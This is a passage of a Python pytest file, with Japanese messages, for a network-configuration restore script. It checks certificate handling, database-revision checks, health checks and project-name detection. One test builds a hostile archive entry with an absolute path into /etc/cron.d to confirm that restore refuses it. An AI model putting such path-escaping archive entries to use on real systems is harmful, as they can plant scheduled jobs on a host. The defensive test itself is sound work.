    expect = ["ok.pem"] if shutil.which("openssl") else ["not-cert.pem", "ok.pem"]
    assert sorted(p.name for p in ca.iterdir()) == expect
    assert "with-key.pem は秘密鍵を含むよう" in r.stdout and "想定外のものは戻しません" in r.stdout


def test_outbound_ca_archive_with_absolute_path_stops_before_any_change(ev):
    cao = inner_tar([reg("/etc/cron.d/x", b"x")])
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"certs-outbound.tar": cao}))
    r = ev.restore(f)
    assert r.returncode == 1 and "certs-outbound.tar" in r.stdout and not ev.changed_anything()


@pytest.mark.skipif(shutil.which("openssl") is None, reason="openssl が必要")
def test_outbound_ca_after_pkcs12_is_restored(ev):
    """PKCS#12 を読ませた openssl が標準入力（find の一覧）を食って、名前順で後ろの CA が黙って抜けない"""
    from test_backup_script import _p12
    cao = inner_tar([reg("certs-outbound/p12.crt", _p12()), reg("certs-outbound/single.pem", CA_PEM),
                     reg("certs-outbound/zz-last.pem", CA_PEM)])
    f = make_archive(ev.tmp / "netconfig-backup-20990101-000000.tar.gz", base_members(**{"certs-outbound.tar": cao}))
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert sorted(p.name for p in (ev.install / "certs-outbound").iterdir()) == ["single.pem", "zz-last.pem"]
    assert "p12.crt は証明書として読めない" in r.stdout


# ------------------------------------------------------------------ 起動の確認と、ダンプの版の確認
def _add_versions(ev):
    d = ev.install / "backend" / "migrations" / "versions"
    d.mkdir(parents=True)
    (d / "0001_initial.py").write_text('revision = "0001_initial"\ndown_revision = None\n')
    (d / "0002_users.py").write_text('revision: str = "0002_users"\ndown_revision = "0001_initial"\n')


def test_newer_dump_stops_before_any_change(ev):
    f = ev.backup()
    _add_versions(ev)
    r = ev.restore(f, FAKE_DUMP_REV="0099_future")
    assert r.returncode == 1 and "0099_future" in r.stdout and "setup.sh で更新" in r.stdout
    assert not ev.changed_anything() and not [c for c in ev.calls() if c.startswith("podman-compose")]


@pytest.mark.parametrize("rev", ["0001_initial", "0002_users"])
def test_known_dump_revision_is_restored(ev, rev):
    f = ev.backup()
    _add_versions(ev)
    r = ev.restore(f, FAKE_DUMP_REV=rev)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "比べられませんでした" not in r.stdout and "復元が完了しました" in r.stdout


def test_dump_without_revision_warns_and_continues(ev):
    f = ev.backup()
    _add_versions(ev)
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "比べられませんでした" in r.stdout


def test_app_not_responding_after_restore_is_an_error(ev):
    f = ev.backup()
    r = ev.restore(f, FAKE_CURL_FAIL="1", RESTORE_HEALTH_TIMEOUT="1")
    assert r.returncode == 1, r.stdout + r.stderr
    assert "起動を確認できませんでした" in r.stdout and "logs --tail 50 backend" in r.stdout
    assert "応答がありません" in r.stdout and "復元が完了しました" not in r.stdout
    assert "マイグレーション中の可能性" in r.stdout and "最長 5 分" in r.stdout
    assert [c for c in ev.calls() if c.startswith("curl")]


@pytest.mark.parametrize("line", ["HTTP_PORT='8080'", 'HTTP_PORT="8080"'])
def test_health_check_port_without_quotes(ev, line):
    ev.env_file.write_text(ENV_A.replace("HTTP_PORT=80", line))
    f = ev.backup()
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert any("http://localhost:8080/api/health" in c for c in ev.calls())


def test_health_check_is_skipped_for_non_numeric_port(ev):
    ev.env_file.write_text(ENV_A.replace("HTTP_PORT=80", "HTTP_PORT=abc"))
    f = ev.backup()
    r = ev.restore(f)
    assert r.returncode == 0, r.stdout + r.stderr
    assert "HTTP_PORT が数字ではない" in r.stdout and not [c for c in ev.calls() if c.startswith("curl")]


def test_dump_newer_than_running_image_stops(ev):
    """コードは新しくても、動いている backend のイメージに版が無ければ止める"""
    f = ev.backup()
    _add_versions(ev)
    r = ev.restore(f, FAKE_DUMP_REV="0002_users", FAKE_IMAGE_REVS="0001_initial")
    assert r.returncode == 1 and "イメージが古い" in r.stdout and not ev.changed_anything()
    r = ev.restore(f, FAKE_DUMP_REV="0002_users", FAKE_IMAGE_REVS="0001_initial 0002_users")
    assert r.returncode == 0, r.stdout + r.stderr


def label_podman(ev, label):
    """コンテナの label のプロジェクト名が label の podman"""
    wrapper = ev.tmp / "label" / "podman"
    wrapper.parent.mkdir()
    wrapper.write_text(f"""#!/bin/bash
if [ "$1" = inspect ]; then
  case "$*" in *State.Running*) echo true ;; *.Name*) echo {label}_db_1 ;; *) echo {label} ;; esac; exit 0
fi
exec "{ev.podman}" "$@"
""")
    wrapper.chmod(0o755)
    ev.podman = wrapper


def test_stops_when_running_project_differs_from_directory_name(ev):
    """label の名前を自動では選ばない: 設置場所の名前と違えば、何も変えずに止めて PROJECT_NAME を案内する"""
    f = ev.backup()
    label_podman(ev, "ncm")
    r = ev.restore(f, PROJECT_NAME="")
    assert r.returncode == 1 and f"sudo PROJECT_NAME=ncm bash {ev.install}/scripts/restore.sh {f}" in r.stdout, r.stdout + r.stderr
    assert "設置場所の名前のほう" not in r.stdout
    assert not ev.changed_anything()


def test_shows_target_and_follows_explicit_project_name(ev):
    f = ev.backup()
    label_podman(ev, "other")
    r = ev.restore(f, PROJECT_NAME="ncm", RESTORE_YES="", stdin="no\n")
    assert "対象: compose のプロジェクト名 ncm ／ DB のコンテナ other_db_1" in r.stdout, r.stdout + r.stderr
    assert "中止しました" in r.stdout and not ev.changed_anything()


def test_failure_guidance_keeps_explicit_project_name(ev):
    f = ev.backup()
    r = ev.restore(f, FAKE_PGRESTORE_FAIL="1")
    assert r.returncode != 0
    guide = r.stdout.split("■ 戻し方", 1)[1]
    commands = [line for line in guide.splitlines() if "restore.sh" in line]
    assert commands and all("sudo PROJECT_NAME=ncm bash " in line for line in commands), r.stdout


def test_stops_when_only_stopped_backend_has_another_name(ev):
    """backend が止まっていて別のプロジェクト名（DB は稼働）のときも、指定なしでは何も変えずに止まる"""
    f = ev.backup()
    label_podman(ev, "ncm")
    inner = ev.podman
    wrapper = ev.tmp / "stopped-podman"
    wrapper.write_text(f"""#!/bin/bash
[ "$1 $2" = "ps -q" ] && [[ "$*" == *service=backend* ]] && exit 0
exec "{inner}" "$@"
""")
    wrapper.chmod(0o755)
    ev.podman = wrapper
    r = ev.restore(f, PROJECT_NAME="")
    assert r.returncode == 1, r.stdout + r.stderr
    assert f"sudo PROJECT_NAME=ncm bash {ev.install}/scripts/restore.sh {f}" in r.stdout
    assert not ev.changed_anything()
